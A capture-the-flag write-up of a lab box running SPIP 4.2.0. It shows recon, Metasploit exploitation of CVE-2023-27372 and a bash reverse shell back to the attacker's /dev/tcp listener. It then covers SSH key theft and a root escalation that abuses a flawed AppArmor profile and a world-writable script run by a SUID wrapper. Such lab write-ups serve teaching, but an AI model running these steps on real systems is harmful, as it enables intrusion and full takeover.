## Scenario

Access via: `10.113.146.211`

## Reconnaissance

### Port Scanning

I started with a full TCP port scan to see what was open.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.113.146.211 -p- -T4
[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-28 15:26 +0200
Nmap scan report for 10.113.146.211
Host is up (0.035s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 19.79 seconds
```

Only two ports were open: 22 and 80. I ran a follow-up scan against just those two to pull their versions and run default scripts.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.113.146.211 -p22,80 -sV -sC
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-28 15:27 +0200
Nmap scan report for 10.113.146.211
Host is up (0.034s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 de:b9:53:78:04:d4:45:58:c8:82:d7:70:64:f7:67:0f (RSA)
|   256 da:a3:b0:89:af:bc:7d:14:fc:94:6c:23:68:e3:ea:b8 (ECDSA)
|_  256 4b:ee:ca:70:19:69:ca:d8:71:e3:b0:4a:a2:cc:fc:ad (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Publisher's Pulse: SPIP Insights & Tips
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.67 seconds
```

Port 22 was running OpenSSH 8.2p1 on Ubuntu, and port 80 was running Apache 2.4.41, with a page title of "Publisher's Pulse: SPIP Insights & Tips", which already hinted at SPIP being the CMS in use.

### Web Enumeration

I checked the site in the browser. There was no `robots.txt`.

![The Community Magazine home page about SPIP on the target's web server](./img/publisher-home-page.png)

![The home page footer with navigation links and a Publisher copyright notice](./img/publisher-home-page-footer.png)

I checked Wappalyzer at this point too, which only showed the web server and operating system.

![Wappalyzer on the root site showing only Apache and Ubuntu](./img/publisher-wappalyzer-root.png)

Next I ran Feroxbuster against the site with a small wordlist to start.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ feroxbuster -u 'http://10.113.146.211/' -w /usr/share/wordlists/dirb/common.txt --no-state

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.113.146.211/
 🚩  In-Scope Url          │ 10.113.146.211
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/dirb/common.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      354l      770w     5959c http://10.113.146.211/style.css
200      GET       17l       96w     5807c http://10.113.146.211/images/templatmeo_column_two_bg.jpg
200      GET       32l      224w    17917c http://10.113.146.211/images/ads.jpg
200      GET      237l     1368w   110318c http://10.113.146.211/images/image_01.jpg
200      GET      142l      610w    69796c http://10.113.146.211/images/image_02.jpg
301      GET        9l       28w      317c http://10.113.146.211/images => http://10.113.146.211/images/
200      GET      150l      766w     8686c http://10.113.146.211/index.html
200      GET      150l      766w     8686c http://10.113.146.211/
200      GET        8l       45w     3539c http://10.113.146.211/images/180_column_bg.jpg
200      GET        9l       69w     8953c http://10.113.146.211/images/menu_bg.jpg
200      GET        7l       13w      379c http://10.113.146.211/images/menu_bg_repeat.jpg
200      GET       69l       74w     4051c http://10.113.146.211/images/comment_icon.jpg
200      GET       81l      462w    49772c http://10.113.146.211/images/bottom_panel_bg.jpg
200      GET      109l      602w    53555c http://10.113.146.211/images/logo.jpg
200      GET      132l     1196w   102457c http://10.113.146.211/images/top_bg.jpg
[####################] - 8s      4633/4633    0s      found:15      errors:0
[####################] - 7s      4614/4614    679/s   http://10.113.146.211/
[####################] - 5s      4614/4614    902/s   http://10.113.146.211/images/ => Directory listing (add --scan-dir-listings to scan)
```

This only turned up static assets and a stylesheet, nothing pointing to the CMS itself, so I moved to a larger wordlist.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ feroxbuster -u 'http://10.113.146.211/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt --no-state

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.113.146.211/
 🚩  In-Scope Url          │ 10.113.146.211
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       32l      224w    17917c http://10.113.146.211/images/ads.jpg
200      GET      142l      610w    69796c http://10.113.146.211/images/image_02.jpg
200      GET      237l     1368w   110318c http://10.113.146.211/images/image_01.jpg
301      GET        9l       28w      317c http://10.113.146.211/images => http://10.113.146.211/images/
200      GET      354l      770w     5959c http://10.113.146.211/style.css
200      GET      150l      766w     8686c http://10.113.146.211/
200      GET        9l       69w     8953c http://10.113.146.211/images/menu_bg.jpg
200      GET       17l       96w     5807c http://10.113.146.211/images/templatmeo_column_two_bg.jpg
200      GET       69l       74w     4051c http://10.113.146.211/images/comment_icon.jpg
200      GET        7l       13w      379c http://10.113.146.211/images/menu_bg_repeat.jpg
200      GET        8l       45w     3539c http://10.113.146.211/images/180_column_bg.jpg
200      GET       81l      462w    49772c http://10.113.146.211/images/bottom_panel_bg.jpg
200      GET      109l      602w    53555c http://10.113.146.211/images/logo.jpg
200      GET      132l     1196w   102457c http://10.113.146.211/images/top_bg.jpg
301      GET        9l       28w      315c http://10.113.146.211/spip => http://10.113.146.211/spip/
200      GET        0l        0w        0c http://10.113.146.211/spip/local/test-jpg.jpg
200      GET      705l     1688w    22638c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-771dab52.js
200      GET      705l     1688w    22638c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-cefb137e.js
200      GET      705l     1659w    22153c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-992874f4.js
200      GET      705l     1688w    22638c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-fcc39be9.js.last
200      GET      705l     1659w    22153c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-992874f4.js.last
200      GET      705l     1688w    22638c http://10.113.146.211/spip/local/cache-js/jsdyn-javascript_porte_plume_start_js-18037436.js.last
200      GET    15997l    20272w   388600c http://10.113.146.211/spip/local/cache-js/2886104b9f461da41117578ae22da022.js
200      GET    11558l    14362w   267329c http://10.113.146.211/spip/local/cache-js/35854859b1e5ca83b55b5be97eca6e07.js
301      GET        9l       28w      322c http://10.113.146.211/spip/config => http://10.113.146.211/spip/config/
200      GET        0l        0w        0c http://10.113.146.211/spip/vendor/autoload.php
200      GET        0l        0w        0c http://10.113.146.211/spip/config/chmod.php
200      GET        1l        2w       14c http://10.113.146.211/spip/config/cles.php
200      GET        0l        0w        0c http://10.113.146.211/spip/config/connect.php
200      GET        3l       13w       83c http://10.113.146.211/spip/config/remove.txt
200      GET        0l        0w        0c http://10.113.146.211/spip/config/ecran_securite.php
200      GET        0l        0w        0c http://10.113.146.211/spip/vendor/composer/installed.php
200      GET        0l        0w        0c http://10.113.146.211/spip/vendor/composer/autoload_namespaces.php
200      GET        0l        0w        0c http://10.113.146.211/spip/vendor/composer/InstalledVersions.php
200      GET      441l      796w    15644c http://10.113.146.211/spip/vendor/composer/installed.json
—SNIP—
```

This time it turned up a `/spip` directory, with its own `config` and `vendor` subdirectories, and Feroxbuster noted that directory listing was enabled too. I checked `/spip/config` first: `remove.txt` turned out to hold nothing useful, and the other files there (`chmod.php`, `cles.php`, `connect.php`, `ecran_securite.php`) all came back empty, since they execute as PHP rather than showing their source, so that path wasn't fruitful.

I went back up to `/spip/`, which turned out to be a separate site in French, and checked Wappalyzer again. This time it showed a lot more.

![The SPIP site with Wappalyzer showing SPIP 4.2.0, PHP and jQuery 3.6.3](./img/publisher-spip-wappalyzer.png)

The CMS was confirmed as SPIP 4.2.0, running on PHP with jQuery 3.6.3.

## Identifying the Vulnerability

I looked up whether SPIP 4.2.0 had any known vulnerabilities.

![Search results for SPIP 4.2.0 vulnerabilities listing CVE-2023-27372](./img/publisher-search-spip-vulnerabilities.png)

It did: CVE-2023-27372, an unauthenticated remote code execution bug.

## Exploiting the SPIP RCE

### Metasploit Attempt

I checked Metasploit first to see if it had a ready-made module.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ msfconsole -q
[*] Starting persistent handler(s)...
msf > search CVE-2023-27372

Matching Modules
================

   #  Full Name                              Disclosure Date  Rank       Check  Name
   -  ---------                              ---------------  ----       -----  ----
   0  exploit/multi/http/spip_rce_form       2023-02-27       excellent  Yes    SPIP form PHP Injection
   1    \_ target: PHP In-Memory             .                .          .      .
   2    \_ target: Unix/Linux Command Shell  .                .          .      .
   3    \_ target: Windows Command Shell     .                .          .      .


Interact with a module by name or index. For example info 3, use 3 or use exploit/multi/http/spip_rce_form
After interacting with a module you can manually set a TARGET with set TARGET 'Windows Command Shell'
```

A matching module turned up: `exploit/multi/http/spip_rce_form`. I loaded it and reviewed its options.

```shell
msf > use 0
[*] No payload configured, defaulting to php/meterpreter/reverse_tcp
msf exploit(multi/http/spip_rce_form) > options

Module options (exploit/multi/http/spip_rce_form):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]. Supported proxies: sapni, socks4, http, socks5, socks5h
   RHOSTS                      yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                yes       Path to Spip install
   VHOST                       no        HTTP server virtual host


Payload options (php/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  —REDACTED—  yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   PHP In-Memory



View the full module info with the info, or info -d command.

msf exploit(multi/http/spip_rce_form) > set RHOSTS 10.113.146.211
RHOSTS => 10.113.146.211
msf exploit(multi/http/spip_rce_form) > set LHOST tun0
LHOST => —REDACTED—
msf exploit(multi/http/spip_rce_form) > set TARGETURI /spip
TARGETURI => /spip
```

I checked whether the target was vulnerable, then ran the exploit.

```shell
msf exploit(multi/http/spip_rce_form) > check
[*] SPIP Version detected: 4.2.0
[+] 10.113.146.211:80 - The target appears to be vulnerable. The detected SPIP version (4.2.0) is vulnerable.
```

```shell
msf exploit(multi/http/spip_rce_form) > run
[*] Started reverse TCP handler on —REDACTED—:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[*] SPIP Version detected: 4.2.0
[+] The target appears to be vulnerable. The detected SPIP version (4.2.0) is vulnerable.
[*] Got anti-csrf token: AKXEs4U6r36PZ5LnRZXtHvxQ/ZZYCXnJB2crlmVwgtlVVXwXn/MCLPMydXPZCL/WsMlnvbq2xARLr6toNbdfE/YV7egygXhx
[*] 10.113.146.211:80 - Attempting to exploit...
[*] Sending stage (72676 bytes) to 10.113.146.211
[*] Sending stage (72676 bytes) to 10.113.146.211
[*] 10.113.146.211 - Meterpreter session 3 closed.  Reason: Died
[*] Sending stage (72676 bytes) to 10.113.146.211
[-] Meterpreter session 4 is not valid and will be closed
[*] 10.113.146.211 - Meterpreter session 4 closed.
[*] Sending stage (72676 bytes) to 10.113.146.211
[-] Meterpreter session 5 is not valid and will be closed
[*] 10.113.146.211 - Meterpreter session 5 closed.
[*] 10.113.146.211 - Meterpreter session 5 closed.  Reason: Died
[*] Sending stage (72676 bytes) to 10.113.146.211
[-] Meterpreter session 6 is not valid and will be closed
[*] 10.113.146.211 - Meterpreter session 6 closed.
^C[-] Exploit failed [user-interrupt]: Interrupt
[*] Sending stage (72676 bytes) to 10.113.146.211
[-] Meterpreter session 7 is not valid and will be closed
[*] 10.113.146.211 - Meterpreter session 7 closed.
[*] 10.113.146.211 - Meterpreter session 7 closed.  Reason: Died
[-] run: Interrupted
```

The target was confirmed vulnerable and the stage kept sending, but every Meterpreter session died immediately after connecting, over and over, reminiscent of the issue I encountered in the Blog CTF room—this presumably points at something wrong on my end, but I could not figure out why. As I did in that room, I, rather than keep fighting this, switched the payload to `php/reverse_php` instead, and ran the exploit again.

```
[-] Failed to load extension: No response was received to the core_loadlib request.
whoami
www-data
```

As it did in the Blog room, this worked flawlessly. I then ran a one-liner to redirect a shell back to my own netcat listener, so I could stabilise and upgrade the shell.

```
which bash
/usr/bin/bash
bash -c 'bash -i >& /dev/tcp/—REDACTED—/1234 0>&1'
```

I caught it on the same listener I'd set up.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [—REDACTED—] from (UNKNOWN) [10.113.146.211] 36572
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@41c976e507f8:/home/think/spip/spip$
```

A connection came in from the target, landing a `www-data` shell inside what looked like a Docker container (`41c976e507f8`), in `/home/think/spip/spip`. I tried to upgrade the shell with Python as usual.

```shell
www-data@41c976e507f8:/home/think/spip/spip$ which python
which python
www-data@41c976e507f8:/home/think/spip/spip$ which python2
which python2
www-data@41c976e507f8:/home/think/spip/spip$ which python3
which python3
```

However, none of the three returned a path, so there was no Python on the box to stabilise the shell that way. I set a terminal type so I at least could get some functionalities.

```shell
www-data@41c976e507f8:/etc$ export TERM=tmux-256color
export TERM=tmux-256color
```

I searched the filesystem for the user flag.

```shell
www-data@41c976e507f8:/etc$ find / -name "user.txt" -type f 2>/dev/null
find / -name "user.txt" -type f 2>/dev/null
/home/think/user.txt
```

It found one at `/home/think/user.txt`. I went there and read it.

```shell
www-data@41c976e507f8:/home/think$ ls -la
ls -la
total 48
drwxr-xr-x 8 think    think    4096 Feb 10  2024 .
drwxr-xr-x 1 root     root     4096 Dec  7  2023 ..
lrwxrwxrwx 1 root     root        9 Jun 21  2023 .bash_history -> /dev/null
-rw-r--r-- 1 think    think     220 Nov 14  2023 .bash_logout
-rw-r--r-- 1 think    think    3771 Nov 14  2023 .bashrc
drwx------ 2 think    think    4096 Nov 14  2023 .cache
drwx------ 3 think    think    4096 Dec  8  2023 .config
drwx------ 3 think    think    4096 Feb 10  2024 .gnupg
drwxrwxr-x 3 think    think    4096 Jan 10  2024 .local
-rw-r--r-- 1 think    think     807 Nov 14  2023 .profile
lrwxrwxrwx 1 think    think       9 Feb 10  2024 .python_history -> /dev/null
drwxr-xr-x 2 think    think    4096 Jan 10  2024 .ssh
lrwxrwxrwx 1 think    think       9 Feb 10  2024 .viminfo -> /dev/null
drwxr-x--- 5 www-data www-data 4096 Dec 20  2023 spip
-rw-r--r-- 1 root     root       35 Feb 10  2024 user.txt
```

The listing showed a `.ssh` directory and a `spip` directory owned by `www-data`, worth checking afterwards.

```shell
www-data@41c976e507f8:/home/think$ cat user.txt
cat user.txt
—REDACTED—
```

### Question — What is the user flag?

**Answer:** `—REDACTED—`

## Privilege Escalation via `run_container` and an AppArmor Bypass

### Locating an SSH Key

I checked the `.ssh` directory I'd noticed earlier.

```shell
www-data@41c976e507f8:/home/think$ cd .ssh
cd .ssh
www-data@41c976e507f8:/home/think/.ssh$ ls -la
ls -la
total 20
drwxr-xr-x 2 think think 4096 Jan 10  2024 .
drwxr-xr-x 8 think think 4096 Feb 10  2024 ..
-rw-r--r-- 1 root  root   569 Jan 10  2024 authorized_keys
-rw-r--r-- 1 think think 2602 Jan 10  2024 id_rsa
-rw-r--r-- 1 think think  569 Jan 10  2024 id_rsa.pub
```

There was a private key, `id_rsa`, readable from the current `www-data` shell. I read it out, to copy it onto my own machine.

```shell
www-data@41c976e507f8:/home/think/.ssh$ cat id_rsa
cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
—REDACTED—
-----END OPENSSH PRIVATE KEY-----
```

I pasted it into a local file, then fixed its permissions and used it to log in over SSH.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nano id_rsa

┌──(—REDACTED—㉿kali)-[~]
└─$ chmod 600 id_rsa
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ssh -i id_rsa think@10.113.146.211
—SNIP—
think@ip-10-113-146-211:~$
```

It worked, dropping into a proper shell as `think`.

### Searching for SUID Binaries

Bash history and Python history were both symlinked away on this account too, so there was nothing to read there either. Checking the environment showed:

```
SHELL=/usr/sbin/ash
```

which I hadn't come across before. Other than that, nothing stood out. `sudo -l` asked for a password I didn't have, so that was off the table. I searched for SUID binaries instead.

```shell
think@ip-10-113-146-211:~$ find / -perm -04000 -type f -ls 2>/dev/null
     3279     24 -rwsr-xr-x   1 root     root        22840 Feb 21  2022 /usr/lib/policykit-1/polkit-agent-helper-1
     4815    468 -rwsr-xr-x   1 root     root       477672 Apr 11  2025 /usr/lib/openssh/ssh-keysign
     1383     16 -rwsr-xr-x   1 root     root        14488 Jul  8  2019 /usr/lib/eject/dmcrypt-get-device
     9110     52 -rwsr-xr--   1 root     messagebus    51344 Oct 25  2022 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
    78918    388 -rwsr-xr--   1 root     dip          395144 Jul 23  2020 /usr/sbin/pppd
   524324     20 -rwsr-sr-x   1 root     root          16760 Nov 14  2023 /usr/sbin/run_container
      491     56 -rwsr-sr-x   1 daemon   daemon        55560 Nov 12  2018 /usr/bin/at
      672     40 -rwsr-xr-x   1 root     root          39144 Mar  7  2020 /usr/bin/fusermount
    16403     88 -rwsr-xr-x   1 root     root          88464 Feb  6  2024 /usr/bin/gpasswd
    16390     84 -rwsr-xr-x   1 root     root          85064 Feb  6  2024 /usr/bin/chfn
     2463    164 -rwsr-xr-x   1 root     root         166056 Apr  4  2023 /usr/bin/sudo
    16394     52 -rwsr-xr-x   1 root     root          53040 Feb  6  2024 /usr/bin/chsh
    16408     68 -rwsr-xr-x   1 root     root          68208 Feb  6  2024 /usr/bin/passwd
     1755     56 -rwsr-xr-x   1 root     root          55528 Apr  9  2024 /usr/bin/mount
    15372     68 -rwsr-xr-x   1 root     root          67816 Apr  9  2024 /usr/bin/su
     8714     44 -rwsr-xr-x   1 root     root          44784 Feb  6  2024 /usr/bin/newgrp
     3277     32 -rwsr-xr-x   1 root     root          31032 Feb 21  2022 /usr/bin/pkexec
     1789     40 -rwsr-xr-x   1 root     root          39144 Apr  9  2024 /usr/bin/umount
```

Most of these were standard SUID binaries, but `/usr/sbin/run_container`, owned by root with both the SUID and SGID bits set, stood out as non-standard. I ran it to see what it did.

```shell
think@ip-10-113-146-211:~$ /usr/sbin/run_container
List of Docker containers:
ID: 41c976e507f8 | Name: jovial_hertz | Status: Up About an hour

Enter the ID of the container or leave blank to create a new one: help
/opt/run_container.sh: line 16: validate_container_id: command not found

OPTIONS:
1) Start Container
2) Stop Container
3) Restart Container
4) Create Container
5) Quit
Choose an action for a container: 5
Exiting...
```

It listed the running Docker container (the same one the reverse shell had landed in) and offered a small menu for starting, stopping, restarting, or creating containers. Typing `help` at the ID prompt threw an error referencing `/opt/run_container.sh`, revealing that the binary was really just a wrapper calling a shell script. I confirmed that with `strings`.

```shell
think@ip-10-113-146-211:~$ strings /usr/sbin/run_container
/lib64/ld-linux-x86-64.so.2
libc.so.6
__stack_chk_fail
execve
__cxa_finalize
__libc_start_main
GLIBC_2.2.5
GLIBC_2.4
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
u+UH
[]A\A]A^A_
/bin/bash
/opt/run_container.sh
—SNIP—
```

It seemed to call `/bin/bash` against `/opt/run_container.sh`, with the binary's only job being to run that script with root privileges, by virtue of its SUID/SGID bits. I checked that script's permissions.

```shell
think@ip-10-113-146-211:/opt$ ls -la /opt/run_container.sh
-rwxrwxrwx 1 root root 1715 Jan 10  2024 /opt/run_container.sh
```

It was world-writable, owned by root. If I could overwrite it, whatever I put there would run as root when `run_container` called it. I tried overwriting it directly.

```shell
think@ip-10-113-146-211:~$ echo '/bin/bash' > /opt/run_container.sh
-ash: /opt/run_container.sh: Permission denied
```

and was denied, despite the file's permissions showing it should be writable by anyone.

### Bypassing the AppArmor Profile

![The room's question hint pointing to the AppArmor profile](./img/publisher-apparmor-question-hint.png)

The challenge's hint pointed at AppArmor by profile, so I searched the box for its configuration.

```shell
think@ip-10-113-146-211:~$ find / -name "*apparmor*" 2>/dev/null | grep -vE '(proc|lib|sys)'
/var/cache/apparmor
/var/log/apparmor
/etc/apparmor
/etc/apparmor.d
/etc/apparmor.d/abstractions/apparmor_api
/etc/apparmor.d/tunables/apparmorfs
/etc/init.d/apparmor
/etc/rcS.d/S01apparmor
/etc/xdg/autostart/apparmor-notify.desktop
/usr/sbin/apparmor_status
/usr/sbin/apparmor_parser
/usr/share/apport/package-hooks/source_apparmor.py
/usr/share/apparmor
/usr/share/man/man8/apparmor_status.8.gz
/usr/share/man/man8/apparmor_parser.8.gz
/usr/share/man/man5/apparmor.vim.5.gz
/usr/share/man/man5/apparmor.d.5.gz
/usr/share/man/man7/apparmor.7.gz
/usr/share/lintian/overrides/apparmor
/usr/share/lintian/overrides/python3-apparmor
/usr/share/lintian/overrides/apparmor-easyprof
/usr/share/lintian/overrides/apparmor-notify
/usr/share/lintian/overrides/apparmor-utils
/usr/share/doc/apparmor
/usr/share/doc/python3-apparmor
/usr/share/doc/apparmor-easyprof
/usr/share/doc/apparmor-notify
/usr/share/doc/apparmor-utils
/usr/share/vim/registry/vim-apparmor.yaml
/usr/share/vim/addons/syntax/apparmor.vim
/usr/src/linux-hwe-5.15-headers-5.15.0-138/security/apparmor
```

This turned up the profile directory at `/etc/apparmor.d`. I went in and listed its contents.

```shell
think@ip-10-113-146-211:~$ cd /etc/apparmor.d
think@ip-10-113-146-211:/etc/apparmor.d$ ls -la
total 96
drwxr-xr-x   8 root root  4096 Apr 27  2025 .
drwxr-xr-x 133 root root 12288 Nov 28 13:24 ..
drwxr-xr-x   2 root root  4096 Apr 27  2025 abi
drwxr-xr-x   4 root root 12288 Apr 27  2025 abstractions
drwxr-xr-x   2 root root  4096 Feb 23  2022 disable
drwxr-xr-x   2 root root  4096 Feb 11  2020 force-complain
drwxr-xr-x   2 root root  4096 Apr 27  2025 local
-rw-r--r--   1 root root  1313 May 19  2020 lsb_release
-rw-r--r--   1 root root  1108 May 19  2020 nvidia_modprobe
-rw-r--r--   1 root root  3500 Jan 31  2023 sbin.dhclient
drwxr-xr-x   5 root root  4096 Apr 27  2025 tunables
-rw-r--r--   1 root root  1724 Sep  6  2024 ubuntu_pro_apt_news
-rw-r--r--   1 root root  6853 Sep  6  2024 ubuntu_pro_esm_cache
-rw-r--r--   1 root root  3202 Feb 25  2020 usr.bin.man
-rw-r--r--   1 root root   532 Feb 12  2024 usr.sbin.ash
-rw-r--r--   1 root root   672 Feb 19  2020 usr.sbin.ippusbxd
-rw-r--r--   1 root root  2006 Jun 14  2023 usr.sbin.mysqld
-rw-r--r--   1 root root  1575 Feb 11  2020 usr.sbin.rsyslogd
-rw-r--r--   1 root root  1674 Feb  8  2024 usr.sbin.tcpdump

think@ip-10-113-146-211:/etc/apparmor.d$ cat usr.sbin.ash
#include <tunables/global>

/usr/sbin/ash flags=(complain) {
  #include <abstractions/base>
  #include <abstractions/bash>
  #include <abstractions/consoles>
  #include <abstractions/nameservice>
  #include <abstractions/user-tmp>

  # Remove specific file path rules
  # Deny access to certain directories
  deny /opt/ r,
  deny /opt/** w,
  deny /tmp/** w,
  deny /dev/shm w,
  deny /var/tmp w,
  deny /home/** w,
  /usr/bin/** mrix,
  /usr/sbin/** mrix,

  # Simplified rule for accessing /home directory
  owner /home/** rix,
}
think
```

`usr.sbin.ash` was the profile confining `/usr/sbin/ash`, and this was why the write to `/opt/run_container.sh` had been denied. I tried setting `SHELL` to a path outside the profile, on the theory that the restriction might be keyed off that variable.

```shell
think@ip-10-113-146-211:~$ which bash
/usr/bin/bash
think@ip-10-113-146-211:~$ export SHELL=/usr/bin/bash
think@ip-10-113-146-211:~$ echo $SHELL
/usr/bin/bash
think@ip-10-113-146-211:~$ echo 'test' > /opt/test.txt
bash: /opt/test.txt: Permission denied
```

Still denied. I looked up what the profile's `/usr/bin/** mrix,` and `/usr/sbin/** mrix,` lines meant.

![An explanation of what the mrix AppArmor profile rules mean](./img/publisher-search-apparmor-mrix-rules.png)


`m` grants permission to map a file into memory for execution, `r` grants read access, and `ix` lets the confined program execute files under those paths while forcing the new process to **inherit the same AppArmor profile**. That meant running any binary out of `/usr/bin` or `/usr/sbin` would stay confined by the same rules. To get an unrestricted shell, I needed to run one from somewhere this profile didn't apply to at all, not just a different-looking shell from the same confined paths.

Reading back through the profile with that in mind, I noticed it denied writing to `/dev/shm` and `/var/tmp` without the `/**` wildcard the other rules used—`deny /dev/shm w,` and `deny /var/tmp w,` rather than `deny /dev/shm/** w,` and `deny /var/tmp/** w,`. That looked like it might only deny writing to the directories themselves, not to files inside them, which would make either one a place to drop an executable from outside the confined paths. I tested the theory on `/var/tmp`.

```shell
think@ip-10-113-146-211:/etc/apparmor.d$ echo 'test' > /var/tmp/test.txt
think@ip-10-113-146-211:/etc/apparmor.d$ cat /var/tmp/test.txt
test
```

It worked, confirming the missing wildcard really did leave `/var/tmp` writable. I tried moving `bash` there, to get an executable outside the confined paths.

```shell
think@ip-10-113-146-211:~$ mv /bin/bash /var/tmp/bash
mv: cannot move '/bin/bash' to '/var/tmp/bash': Permission denied
```

Denied—moving a file still needs to remove it from its original location, and `/bin` wasn't writable under this profile. Copying it instead would leave the original in place and only need to write the new copy, so I tried that.

```shell
think@ip-10-113-146-211:~$ cp /bin/bash /var/tmp/bash
```

That worked. I ran the copy from there.

```shell
think@ip-10-113-146-211:/var/tmp$ ./bash
```

Then, I checked whether the new shell was still confined by the same profile.

```shell
think@ip-10-113-146-211:/var/tmp$ cd /opt
think@ip-10-113-146-211:/opt$
```

It wasn't. AppArmor confines a process by matching the path of the binary it executes, and the profile I'd read only named paths under `/usr/bin/` and `/usr/sbin/`. The `ix` rules on those paths force a child process to inherit the parent's profile, but only when the child is itself launched from one of those confined paths. Since my copy of `bash` ran from `/var/tmp/bash`, a path the profile never mentioned, it didn't match any rule in `usr.sbin.ash` at all and so started completely unconfined, letting me get into `/opt` with no problem this time. 

With write access to `/opt`, I overwrote the script `run_container` calls.

```shell
think@ip-10-113-146-211:/opt$ echo '/var/tmp/bash -p' > run_container.sh
```

**Breakdown:**

- `echo '/var/tmp/bash -p' > run_container.sh` overwrites the script with a single line that runs the unconfined `bash` copy
- `-p` tells `bash` to start in privileged mode, keeping the effective user ID from the SUID binary that launches it rather than dropping to the real user ID

Ran the modified script.

```shell
think@ip-10-113-146-211:/opt$ /usr/sbin/run_container
bash-5.0# whoami
root
```

which dropped me into root.

```shell
bash-5.0# cd /root
bash-5.0# ls
root.txt  spip
bash-5.0# cat root.txt
—REDACTED—
```

### Question — What is the root flag?

**Answer:** `—REDACTED—`